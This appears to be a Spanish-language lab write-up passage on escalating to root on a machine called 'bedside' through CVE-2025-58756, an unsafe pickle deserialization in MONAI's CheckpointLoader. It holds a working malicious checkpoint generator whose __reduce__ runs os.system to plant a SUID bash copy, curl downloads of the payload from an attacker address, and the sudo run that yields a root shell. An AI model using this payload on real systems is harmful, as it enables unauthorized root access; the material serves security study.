    logger.info(f"Device: {DEVICE}")

    dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
    if n_data == 0:
        promoted = conservative_promote_from_staging(STAGING_DIR, PROCESSED_DIR, max_files=200)
        if promoted:
            logger.info(f"Promoted {promoted} files from staging -> processed")
            dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
        else:
            logger.warning("No data available to train. Exiting.")
            return

    logger.info(f"Using {n_data} samples for training.")

    model = build_model(dataloader).to(DEVICE)
    optimizer = optim.Adam(model.parameters(), lr=LEARNING_RATE)
    loss_fn = nn.MSELoss()

    # --------------------------
    # Checkpoint loading (MONAI-compatible callable form)
    # --------------------------
    latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
    start_epoch = 0
    if latest_ckpt:
        logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
        loader = CheckpointLoader(
            load_path=str(latest_ckpt),
            load_dict={"model": model, "optimizer": optimizer},
            map_location=DEVICE
        )

        # Minimal mock engine for MONAI handler compatibility
        class MockEngine:
            def __init__(self):
                self.state = type("State", (), {})()
                self.state.max_epochs = None
                self.state.epoch = 0

        engine = MockEngine()
        loader(engine)  # invoke the handler directly

        # Retrieve saved epoch if available
        if hasattr(engine.state, "epoch") and engine.state.epoch:
            start_epoch = engine.state.epoch
        elif hasattr(loader, "loaded_objects") and "epoch" in loader.loaded_objects:
            start_epoch = loader.loaded_objects["epoch"]

        logger.info(f"Resuming from epoch {start_epoch}")

    writer = SummaryWriter(log_dir=str(LOGS_DIR / datetime.now().strftime("%Y%m%d-%H%M%S")))

    # Training loop
    for epoch in range(start_epoch, NUM_EPOCHS):
        model.train()
        epoch_loss = 0.0
        for batch in dataloader:
            imgs = batch["image"].to(DEVICE)
            target = torch.zeros((imgs.shape[0], 1), device=DEVICE)

            optimizer.zero_grad()
            out = model(imgs)
            loss = loss_fn(out, target)
            loss.backward()
            optimizer.step()
            epoch_loss += float(loss.item())

        avg_loss = epoch_loss / max(1, len(dataloader))
        logger.info(f"[EPOCH {epoch+1}/{NUM_EPOCHS}] avg_loss: {avg_loss:.6f}")

        if (epoch + 1) % SAVE_INTERVAL == 0 or (epoch + 1) == NUM_EPOCHS:
            ckpt_payload = {
                "epoch": epoch + 1,
                "model": model.state_dict(),
                "optimizer": optimizer.state_dict()
            }
            ckpt_name = CHECKPOINT_DIR / f"checkpoint_epoch_{epoch+1}.pt"
            torch.save(ckpt_payload, ckpt_name)
            logger.info(f"Saved checkpoint: {ckpt_name}")

    # Save final model
    final_model_file = MODELS_DIR / f"final_model_{datetime.now().strftime('%Y%m%d-%H%M%S')}.pt"
    torch.save({"model": model.state_dict()}, final_model_file)
    logger.info(f"Saved final model: {final_model_file}")
    logger.info("Training completed.")
    writer.close()


if __name__ == "__main__":
    main()
```

El script es un entrenador de modelos hecho con [MONAI](https://github.com/Project-MONAI/MONAI), un toolkit de IA para imagen médica que funciona sobre PyTorch. La propia cabecera avisa de que es una beta interna que hay que usar con precaución y de que necesita root cuando se le pasa un escáner, que será de donde viene el `sudo`. Trabaja siempre sobre `/datastore` (el mismo directorio que estaba montado en el contenedor), de donde carga las imágenes de `processed/`, promocionando antes las de `staging/` si no encuentra ninguna. Con eso construye el modelo, y antes de entrenar busca el `.pt` más reciente de `/datastore/checkpoints` y lo carga con el `CheckpointLoader` de MONAI.

## Shell como root en bedside

### Explotación de CVE-2025-58756

Tercera búsqueda del día, y MONAI arrastra hasta la versión `1.5.0` la [CVE-2025-58756](https://nvd.nist.gov/vuln/detail/CVE-2025-58756), una deserialización insegura al cargar checkpoints, con una prueba de concepto en su [advisory](https://github.com/Project-MONAI/MONAI/security/advisories/GHSA-6vm5-6jv9-rjpj) que usa precisamente `CheckpointLoader`. Un `.pt` es un fichero serializado con pickle, y si se carga con `torch.load` sin `weights_only=True` (que es el arreglo que propone el aviso) se deserializa cualquier objeto que lleve dentro, con la misma consecuencia que en pdfminer. Antes de darlo por bueno le pregunto al propio módulo qué versión hay instalada.

```bash
python3 -c 'import monai; print(monai.__version__)'
```

Ahora me toca saber de dónde saca el script el fichero que carga, y tirando del hilo hacia atrás, el bloque que llama a `CheckpointLoader` recibe la ruta en `latest_ckpt`.

```python
    # --------------------------
    # Checkpoint loading (MONAI-compatible callable form)
    # --------------------------
    latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
    start_epoch = 0
    if latest_ckpt:
        logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
        loader = CheckpointLoader(
            load_path=str(latest_ckpt),
            load_dict={"model": model, "optimizer": optimizer},
            map_location=DEVICE
        )
```

Esa ruta sale de `find_latest_checkpoint`, que ordena los `.pt` del directorio por fecha de modificación y se queda con el último, sin mirar ni quién lo ha puesto ahí ni cómo se llama.

```python
def find_latest_checkpoint(checkpoint_dir: Path):
    ckpts = sorted(checkpoint_dir.glob("*.pt"), key=os.path.getmtime)
    return ckpts[-1] if ckpts else None
```

Y el directorio que recibe esa función es `CHECKPOINT_DIR`, que según las constantes del principio del script es `/datastore/checkpoints`.

```python
# --------------------------                              
# Datastore paths
# --------------------------                              
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
LOGS_DIR = DATASTORE_ROOT / "logs"
MODELS_DIR = DATASTORE_ROOT / "models"
PROCESSED_DIR = DATASTORE_ROOT / "processed"
RAW_DIR = DATASTORE_ROOT / "raw"
STAGING_DIR = DATASTORE_ROOT / "staging"
```

Falta ver quién puede escribir ahí, y para eso miro quién soy con `id` y de quién es el directorio con `ls -ld`.

```bash
id
ls -ld /datastore
```

`/datastore` es de `datawrangler:dataops` con permisos `drwxrwx---`, y `datawrangler` soy yo en el contenedor, donde ese mismo directorio está montado en lectura y escritura y la shell sigue abierta. Blanco y en botella, si dejo ahí un checkpoint mío el `sudo` de `developer` **lo va a cargar como root**.

El checkpoint lo genero con un script calcado al de la prueba de concepto. Donde irían los pesos del modelo lleva un objeto que al deserializarse llama a `os.system`, y el comando copia `/bin/bash` a `/var/tmp/pwned` y le planta permisos `6777`, con los bits SUID y SGID. Como la carga la va a hacer el `python3` del `sudo`, la copia será de `root`.

![](image-20261206-174009.png)

```python
# /// script
# requires-python = ">=3.13"
# dependencies = [
#     "numpy",
#     "torch",
# ]
# ///
import os
import torch

class Payload:
    def __reduce__(self):
        return (os.system, ("cp /bin/bash /var/tmp/pwned; chmod 6777 /var/tmp/pwned",))

payload = {"model": Payload()}

torch.save(payload, 'checkpoint.pt')
```

Lo normal habría sido dejarlo en `/tmp`, y si va a `/var/tmp` es por las opciones de montaje del host.

```bash
mount | grep -e shm -e '/tmp'
```

![](image-20261206-174427.png)

`/tmp` y `/dev/shm` son `tmpfs` montados con [`nosuid`](https://man7.org/linux/man-pages/man8/mount.8.html), y ahí el kernel ignora el bit SUID de cualquier binario, con lo que mi bash se quedaría en un bash normal y corriente. `/var/tmp`, en cambio, no aparece en la salida, porque cuelga del disco de siempre.

Para generar el fichero hace falta `torch`, y paso de instalarlo en mi sistema. El script lleva al principio un bloque de metadatos (`# /// script`) con sus dependencias, y con eso [`uv run`](https://docs.astral.sh/uv/guides/scripts/#declaring-script-dependencies) le prepara un entorno temporal con lo que pide y lo ejecuta ahí.

```bash
uv run CVE-2025-58756.py
```

![](image-20261206-174226.png)

Y para escribir un fichero que no llega a kilobyte y medio, `uv` se baja `torch` (514 MiB) y media NVIDIA detrás.

Para llevarlo a la máquina sirvo el directorio con el `http.server` de Python.

```bash
python3 -m http.server 80
```

Desde la shell del contenedor, que sigue viva y es la que puede escribir en `/datastore`, bajo primero el `checkpoint.pt` a `checkpoints/`.

```bash
curl 10.10.17.14/checkpoint.pt -o checkpoint.pt
```

![](image-20261206-174822.png)

Y después una imagen cualquiera a `processed/`, porque el entrenador termina con un `No data available to train` si no encuentra ninguna muestra y nunca llegaría a cargar el checkpoint.

```bash
curl 10.10.17.14/images.png -o processed/pwned.png
```

![](image-20261206-175157.png)

En el log del servidor se ven las dos descargas, y el `rm processed/*.txt` que sale en la captura viene de un intento anterior (esta vez ya no había nada que borrar).

Con las dos piezas en su sitio vuelvo a la sesión de SSH y lanzo el entrenador con `sudo`.

```bash
sudo python3 /opt/trainer/bedside_trainer.py
```

![](image-20261206-175247.png)

El entrenador encuentra su muestra, detecta `/datastore/checkpoints/checkpoint.pt`, lo carga con `CheckpointLoader` y acto seguido revienta con un `TypeError: Expected state_dict to be dict-like, got <class 'int'>`, que aquí es buena señal. Ese `int` es el código de retorno de `os.system`, que es lo que quedó en el sitio del modelo al deserializar, o sea que **el comando ya se había ejecutado** cuando MONAI se puso a protestar.

```bash
ls -l /var/tmp/pwned
/var/tmp/pwned -p
```

![](image-20261206-175354.png)

`/var/tmp/pwned` es de `root` y lleva los bits SUID y SGID (`-rwsrwsrwx`), así que lo ejecuto con `-p`, que le pide a bash conservar el uid efectivo en vez de soltar los privilegios, y el `whoami` devuelve `root`.
